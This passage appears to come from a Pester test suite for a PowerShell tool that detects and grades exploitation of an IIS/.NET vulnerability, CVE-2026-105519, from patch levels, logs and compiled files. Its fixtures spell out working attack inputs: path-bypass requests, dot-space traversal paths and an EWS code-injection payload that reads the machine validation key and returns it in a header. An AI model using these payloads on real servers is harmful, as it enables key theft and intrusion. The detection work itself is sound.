        @{ Name = 'a hotpatched Server 2025'; Platform = 'Windows Server 2025'; Family = '4.8.1'; V4 = '4.8.9366.0'; Os = '10.0.26100.33922'; Kb = @('KB5134633', 'KB5143588'); State = 'Patched'; Required = @() }
        @{ Name = 'Server 2025 on the December 8 standard update, above the hotpatch build'; Platform = 'Windows Server 2025'; Family = '4.8.1'; V4 = '4.8.9366.0'; Os = '10.0.26100.34029'; Kb = @('KB5134635'); State = 'Vulnerable'; Required = @('5143580') }
        @{ Name = 'Server 2025 on the December 8 hotpatch'; Platform = 'Windows Server 2025'; Family = '4.8.1'; V4 = '4.8.9366.0'; Os = '10.0.26100.33917'; Kb = @('KB5134633'); State = 'Vulnerable'; Required = @('5143580') }
        @{ Name = 'Windows 11 24H2 on a later standard update'; Platform = 'Windows 11 version 24H2'; Family = '4.8.1'; V4 = '4.8.9366.0'; Os = '10.0.26100.10300'; Kb = @(); State = 'Patched'; Required = @() }
        @{ Name = 'a Windows build that could not be read'; Platform = 'Windows Server 2019'; Family = '4.8'; V4 = '4.8.4813.0'; Os = ''; Kb = $null; State = 'Unknown'; Required = @() }
    ) {
        $arguments = @{ Platform = $Platform; Family = $Family; HasFramework35 = $false; InstalledV4 = $V4; InstalledV2 = ''; OsBuild = $Os }
        if ($null -ne $Kb) { $arguments.InstalledKb = $Kb }
        $result = Get-NemesIISPatchState @arguments
        $result.State | Should -Be $State
        @($result.RequiredKb) | Should -Be $Required
    }

    It 'calls a hotpatch-range build unknown when the installed updates cannot be listed' {
        $result = Get-NemesIISPatchState -Platform 'Windows Server 2025' -Family '4.8.1' -HasFramework35 $false -InstalledV4 '4.8.9366.0' -InstalledV2 '' -OsBuild '10.0.26100.33922'
        $result.State | Should -Be 'Unknown'
        $result.Detail | Should -Match 'hotpatch KB5143588 is installed is unknown'
    }

    It 'shows the Windows row and the KB to install' {
        $state = New-HostState -Build '4.8.4813.0' -Pending $false
        $state.Patch = Get-NemesIISPatchState -Platform 'Windows Server 2022' -Family '4.8' -HasFramework35 $false -InstalledV4 '4.8.4813.0' -InstalledV2 '' -OsBuild '10.0.20348.6016'
        $root = Join-Path $TestDrive 'windows-row'
        New-Evidence -Root $root -Outcome 'clean'
        $text = Get-ReportText -Root $root -HostState $state
        $text | Should -Match 'Windows \(CVE-2026-105519\): installed build 10\.0\.20348\.6016, fixed build 10\.0\.20348\.6019 \(KB5143584\): below the fixed build'
        $text | Should -Match 'State: VULNERABLE\. Needs KB5143584 or a later cumulative update'
        $text | Should -Match 'Install the update and restart'
    }
}

Describe 'CVE-2026-105519 in IIS logs' {
    BeforeAll {
        $script:BypassLog = Join-Path $TestDrive 'u_ex261210.log'
        $lines = @($script:Fields,
            (New-LogLine -Date '2026-12-10' -Time '07:00:00' -Method 'GET' -Stem '/protected/report.aspx.js/?\..\\\?rid=1' -Client '192.0.2.120' -Status 200 -Taken 8),
            (New-LogLine -Date '2026-12-10' -Time '07:00:01' -Method 'GET' -Stem '/protected/web.config.js/?\..\\\?rid=2' -Client '192.0.2.120' -Status 404 -Taken 3),
            (New-LogLine -Date '2026-12-10' -Time '07:00:02' -Method 'GET' -Stem '/search/' -Query 'q=/?x' -Client '192.0.2.10' -Status 200 -Taken 5))
        [System.IO.File]::WriteAllLines($script:BypassLog, $lines, (New-Object System.Text.UTF8Encoding($false)))
        $script:Ncsa = Join-Path $TestDrive 'ncsa-bypass.log'
        Set-Content -LiteralPath $script:Ncsa -Value '192.0.2.121 - - [10/Dec/2026:07:00:00 +0000] "GET /protected/report.aspx.js/..?\..\\\?rid=3 HTTP/1.1" 200 512'
    }

    It 'counts only requests whose logged path holds the query' {
        $found = Find-NemesIISLogEvidence -File @($script:BypassLog, $script:Ncsa) -SinceUtc ([datetime]'2026-12-01')
        $found.BypassTotal | Should -Be 2
        $found.BypassByStatus.'200' | Should -Be 1
        $found.BypassByStatus.'404' | Should -Be 1
        $found.Total | Should -Be 0
        @($found.BypassHits | ForEach-Object { $_.Client }) | Should -Be @('192.0.2.120', '192.0.2.120')
    }

    It 'grades <Name> as <Expected>' -ForEach @(
        @{ Name = 'a request answered 2xx'; Values = @{ BypassServed = 1; BypassReached = 2 }; Expected = 'SUSPECTED' }
        @{ Name = 'requests answered otherwise'; Values = @{ BypassReached = 2 }; Expected = 'TARGETED' }
        @{ Name = 'a served request beside a NemesIIS 200'; Values = @{ BypassServed = 1; BypassReached = 1; Executed = 1; Attempts = 1 }; Expected = 'LIKELY_COMPROMISED' }
    ) {
        Get-NemesIISVerdict @Values | Should -Be $Expected
    }
}

Describe 'CVE-2026-105519 precondition' {
    It 'names sites with Forms authentication and a deny rule, and flags static keys only' {
        $secure = New-Item -ItemType Directory -Force -Path (Join-Path $TestDrive 'forms-site/admin')
        Set-Content -LiteralPath (Join-Path $secure.Parent.FullName 'web.config') -Value '<configuration><system.web><authentication mode="Forms" /><machineKey validationKey="fixture-static-key" validation="SHA1" /></system.web></configuration>'
        Set-Content -LiteralPath (Join-Path $secure 'web.config') -Value '<configuration><system.web><authorization><deny users="?" /></authorization></system.web></configuration>'
        $auto = New-Item -ItemType Directory -Force -Path (Join-Path $TestDrive 'auto-site')
        Set-Content -LiteralPath (Join-Path $auto 'web.config') -Value '<configuration><location path="admin"><system.web><authorization><deny users="?" /></authorization></system.web></location><system.web><authentication mode="Forms" /><machineKey validationKey="AutoGenerate,IsolateApps" /></system.web></configuration>'
        $open = New-Item -ItemType Directory -Force -Path (Join-Path $TestDrive 'open-site')
        Set-Content -LiteralPath (Join-Path $open 'web.config') -Value '<configuration><system.web><authentication mode="Forms" /></system.web></configuration>'
        $sites = @(
            [pscustomobject]@{ Name = 'Secure'; PhysicalPaths = @($secure.Parent.FullName) },
            [pscustomobject]@{ Name = 'Auto'; PhysicalPaths = @($auto.FullName) },
            [pscustomobject]@{ Name = 'Open'; PhysicalPaths = @($open.FullName) })
        $found = @(Find-NemesIISFormsExposure -Site $sites)
        @($found | ForEach-Object { $_.Site }) | Should -Be @('Secure', 'Auto')
        @($found[0].StaticMachineKey).Count | Should -Be 1
        @($found[1].StaticMachineKey).Count | Should -Be 0
    }
}

Describe 'Update selection' {
    BeforeAll {
        $script:Offer = @{
            Windows = [pscustomobject]@{ Title = '2026-12 Cumulative Update for Microsoft server operating system version 21H2 for x64-based Systems (KB5143584)'; KBArticleIDs = @('5143584') }
            LaterWindows = [pscustomobject]@{ Title = '2027-01 Cumulative Update for Microsoft server operating system version 21H2 for x64-based Systems (KB5150001)'; KBArticleIDs = @('5150001') }
            Framework = [pscustomobject]@{ Title = '2026-12 Cumulative Update for .NET Framework 3.5, 4.8 and 4.8.1 for Microsoft server operating system version 21H2 (KB5137287)'; KBArticleIDs = @('5137287') }
            LaterFramework = [pscustomobject]@{ Title = '2027-01 Cumulative Update for .NET Framework 3.5, 4.8 and 4.8.1 for Microsoft server operating system version 21H2 (KB5150002)'; KBArticleIDs = @('5150002') }
        }
    }

    It 'chooses <Name>' -ForEach @(
        @{ Name = 'the named Windows update'; Offered = @('Windows', 'LaterFramework'); Kb = @('5143584'); WindowsKb = @('5143584'); Expected = @('Windows') }
        @{ Name = 'a later Windows update, not a .NET one, when the named one is not offered'; Offered = @('LaterWindows', 'LaterFramework'); Kb = @('5143584'); WindowsKb = @('5143584'); Expected = @('LaterWindows') }
        @{ Name = 'the named .NET update and a later Windows update'; Offered = @('Framework', 'LaterWindows'); Kb = @('5137287', '5143584'); WindowsKb = @('5143584'); Expected = @('Framework', 'LaterWindows') }
        @{ Name = 'a later .NET update for a .NET-only need'; Offered = @('LaterWindows', 'LaterFramework'); Kb = @('5137287'); WindowsKb = @(); Expected = @('LaterFramework') }
    ) {
        $offered = @($Offered | ForEach-Object { $script:Offer[$_] })
        $choice = Select-NemesIISOfferedUpdate -Offered $offered -Kb $Kb -WindowsKb $WindowsKb
        @($choice.Updates | ForEach-Object { $update = $_; @($script:Offer.Keys | Where-Object { $script:Offer[$_] -eq $update }) }) | Should -Be $Expected
    }
}

Describe 'CVE-2026-105519 in collected evidence' {
    It 'reports a served request, the precondition and the keys to replace without revealing them' {
        $root = Join-Path $TestDrive 'path-bypass'
        New-Evidence -Root $root -Outcome 'clean'
        $log = Join-Path $root 'LogFiles/W3SVC1/u_ex261209.log'
        [System.IO.File]::AppendAllLines($log, [string[]]@(
                (New-LogLine -Time '07:00:00' -Method 'GET' -Stem '/protected/web.config.js/?\..\\\?rid=1' -Client '192.0.2.120' -Status 200 -Taken 8),
                (New-LogLine -Time '07:00:01' -Method 'GET' -Stem '/protected/report.aspx.js/?\..\\\?rid=2' -Client '192.0.2.120' -Status 404 -Taken 3)))
        Set-Content -LiteralPath (Join-Path $root 'wwwroot/web.config') -Value '<configuration><system.web><authentication mode="Forms" /><authorization><deny users="?" /></authorization><machineKey validationKey="fixture-static-key" validation="SHA1" /></system.web></configuration>'
        $run = Invoke-Check -Root $root
        $run.Exit | Should -Be 2
        $run.Report.Verdict | Should -Be 'SUSPECTED'
        $run.Report.BypassRequestTotal | Should -Be 2
        $run.Text | Should -Match 'CVE-2026-105519 requests: 2 \(1 x 200, 1 x 404\)'
        $run.Text | Should -Match 'SERVED  2026-12-09 07:00:00  from 192\.0\.2\.120  status 200'
        $run.Text | Should -Match 'CVE-2026-105519 PRECONDITION'
        $run.Text | Should -Match 'hold a static machine key that a CVE-2026-105519 request could have disclosed'
        $run.Text | Should -Not -Match 'fixture-static-key'
        $run.Json | Should -Not -Match 'fixture-static-key'
    }
}

Describe 'Injection under an application folder' {
    BeforeAll {
        $ls = [string][char]0x2028
        $script:EwsStem = '/EWS/X",1)' + $ls + (@('#End+ExternalSource', '#If+Nq', '#Else',
                'Dim+s=CType(System.Web.Configuration.WebConfigurationManager.GetSection("system.web/machineKey"),System.Web.Configuration.MachineKeySection):Response.Headers("X-K")=s.ValidationKey',
                'Response.Headers("ETag")="0000000000000000"', 'Response.End()', 'End+Sub', '#Const+Nq+=+True', 'Interface+Z1', '#End+If') -join $ls) +
            $ls + '#ExternalSource("BBBBBBBB/...+/...+/...+/...+/...+/Owa/popout.aspx/wssecurity/x509cert'
        $script:EwsTraversal = '/EWS/' + ('A' * 200) + '/...+/...+/...+/...+/...+/Owa/popout.aspx/wssecurity/x509cert'
        $script:EwsProbe = '/EWS/' + ('A' * 200) + '/...+/...+/...+/nq-no-such-page.aspx/wssecurity/x509cert'
    }

    It 'recognises <Name>' -ForEach @(
        @{ Name = 'the payload with the separator logged raw'; Path = { $script:EwsStem }; Expected = 'injection prefix and injection directive and dot-space traversal' }
        @{ Name = 'the payload percent-encoded'; Path = { '/EWS/X%22%2C1%29%E2%80%A8%23End%20ExternalSource%E2%80%A8r.End' }; Expected = 'injection prefix and injection directive' }
        @{ Name = 'the traversal to another application''s page'; Path = { $script:EwsTraversal }; Expected = 'dot-space traversal' }
        @{ Name = 'the probe'; Path = { $script:EwsProbe }; Expected = 'dot-space traversal' }
    ) {
        Test-NemesIISExploitPath -Path (& $Path) | Should -Be $Expected
    }

    It 'ignores <Name>' -ForEach @(
        @{ Name = 'an EWS call'; Path = '/EWS/Exchange.asmx' }
        @{ Name = 'the OWA logon page'; Path = '/owa/auth/logon.aspx' }
        @{ Name = 'a pair of arguments in a path'; Path = '/api/items(1,1)/detail' }
        @{ Name = 'an ellipsis in a file name'; Path = '/docs/and.../more.../readme.txt' }
        @{ Name = 'a page about the directive'; Path = '/kb/end+externalsource.aspx' }
    ) {
        Test-NemesIISExploitPath -Path $Path | Should -Be ''
    }

    It 'reads key theft and process listing from the payload' {
        Get-NemesIISCapability -Text $script:EwsStem | Should -Be 'key theft'
        Get-NemesIISCapability -Text 'Response.Headers("P")=String.Join(",",Process.GetProcesses())' | Should -Be 'process listing'
    }

    It 'finds the injection in compiled files, and not in ordinary generated source' {
        $root = New-Item -ItemType Directory -Force -Path (Join-Path $TestDrive 'ews-temp/root/aa/bb')
        $ls = [string][char]0x2028
        [System.IO.File]::WriteAllText((Join-Path $root 'popout.aspx.cccc.compiled'), ('<preserve virtualPath="/EWS/X",1)' + $ls + '#End ExternalSource" />'), (New-Object System.Text.UTF8Encoding($false)))
        [System.IO.File]::WriteAllBytes((Join-Path $root 'App_Web_popout.aspx.dddd.x.dll'), ([byte[]](1, 2) + [System.Text.Encoding]::Unicode.GetBytes('X",1)' + $ls + 'MachineKeySection')))
        Set-Content -LiteralPath (Join-Path $root 'App_Web_default.aspx.eeee.0.vb') -Value "#ExternalSource(`"/default.aspx`",1)`r`nResponse.Write(1)`r`n#End ExternalSource"
        $found = Find-NemesIISCompiledEvidence -Root @((Join-Path $TestDrive 'ews-temp')) -SinceUtc ([datetime]'2000-01-01')
        @($found.Artifacts | ForEach-Object { '{0} | {1} | {2}' -f (Split-Path $_.Path -Leaf), $_.Indicators, $_.Capability } | Sort-Object) | Should -Be @(
            'App_Web_popout.aspx.dddd.x.dll | injection prefix | key use, key theft',
            'popout.aspx.cccc.compiled | injection prefix | '
        )
    }

    It 'reads a compilation error on an exploit path from event 1310' {
        $values = @('3007', 'A compilation error has occurred.', '12/13/2026 9:06:12 PM', '', '', '', '', '', '',
            'http://mail.example.test/EWS/AAAA/...+/...+/...+/...+/...+/Owa/popout.aspx/wssecurity/x509cert',
            '/EWS/AAAA/...+/...+/...+/...+/...+/Owa/popout.aspx/wssecurity/x509cert', '192.0.2.160', '', 'False', '',
            'BC30009: Missing required whitespace.')
        $item = ConvertFrom-NemesIISCompileError -Value $values -TimeUtc ([datetime]'2026-12-13 21:06:12')
        $item.Client | Should -Be '192.0.2.160'
        $item.Compiler | Should -Be 'BC30009'
        $item.Reason | Should -Be 'dot-space traversal'
        ConvertFrom-NemesIISCompileError -Value (@('3005') + $values[1..15]) -TimeUtc ([datetime]'2026-12-13') | Should -BeNullOrEmpty
        ConvertFrom-NemesIISCompileError -Value @('3007', 'A compilation error has occurred.', 'http://mail.example.test/owa/auth/logon.aspx', '192.0.2.10') -TimeUtc ([datetime]'2026-12-13') | Should -BeNullOrEmpty
        Get-NemesIISVerdict -CompileErrors 1 | Should -Be 'SUSPECTED'
    }

    It 'grades the field case as likely compromised and says the keys went to the attacker' {
        $root = Join-Path $TestDrive 'ews-host'
        New-Evidence -Root $root -Outcome 'clean'
        $log = Join-Path $root 'LogFiles/W3SVC1/u_ex261209.log'
        [System.IO.File]::AppendAllLines($log, [string[]]@(
                (New-LogLine -Time '21:06:00' -Method 'POST' -Stem $script:EwsProbe -Client '192.0.2.160' -Status 404 -Taken 15),
                (New-LogLine -Time '21:06:12' -Method 'POST' -Stem $script:EwsTraversal -Client '192.0.2.160' -Status 500 -Taken 900),
                (New-LogLine -Time '21:06:40' -Method 'POST' -Stem $script:EwsStem -Client '192.0.2.160' -Status 200 -Taken 610),
                (New-LogLine -Time '21:06:41' -Method 'POST' -Stem $script:EwsStem -Client '192.0.2.160' -Status 200 -Taken 590),
                (New-LogLine -Time '21:07:00' -Method 'GET' -Stem '/EWS/Exchange.asmx' -Client '192.0.2.10' -Status 401 -Taken 3)))
        $run = Invoke-Check -Root $root
        $run.Exit | Should -Be 3
        $run.Report.Verdict | Should -Be 'LIKELY_COMPROMISED'
        $run.Report.LogRequestTotal | Should -Be 4
        $run.Text | Should -Match '2 requests answered 200 carried code that reads or uses the machine keys'
    }
}
